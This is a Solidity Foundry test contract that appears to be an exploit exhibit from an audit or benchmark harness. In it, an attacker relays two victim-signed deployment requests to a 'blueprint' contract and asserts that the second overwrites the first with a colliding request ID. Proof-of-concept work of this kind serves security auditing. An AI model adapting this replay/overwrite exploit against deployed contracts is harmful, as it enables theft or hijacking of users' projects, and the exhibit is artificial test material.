// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_185_L04_r1 is ExhibitHarness {
    uint256 private constant PK = 0xA11CE;

    function _sign(uint256 pk, bytes32 digest) private returns (bytes memory) {
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        address victim = vm.addr(PK);
        address attacker = address(0xB0B);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        bytes32 pid = projectId;
        string memory proposal = "proposal";
        string memory url1 = "https://a.example";
        string memory url2 = "https://b.example";

        bytes memory sig1 = _sign(PK, blueprint.getRequestDeploymentDigest(pid, proposal, url1));
        bytes memory sig2 = _sign(PK, blueprint.getRequestDeploymentDigest(pid, proposal, url2));

        vm.prank(attacker);
        bytes32 req1 = blueprint.createProjectIDAndDeploymentRequestWithSig(pid, proposal, url1, sig1);
        assertTrue(req1 != bytes32(0), "first relay failed");

        vm.prank(attacker);
        bool secondOk;
        bytes32 req2;
        try blueprint.createProjectIDAndDeploymentRequestWithSig(pid, proposal, url2, sig2) returns (bytes32 r) {
            secondOk = true;
            req2 = r;
        } catch {
            secondOk = false;
        }

        assertTrue(secondOk, "second relay reverted: no overwrite");
        assertEq(req1, req2, "requestID collision expected");
    }
}
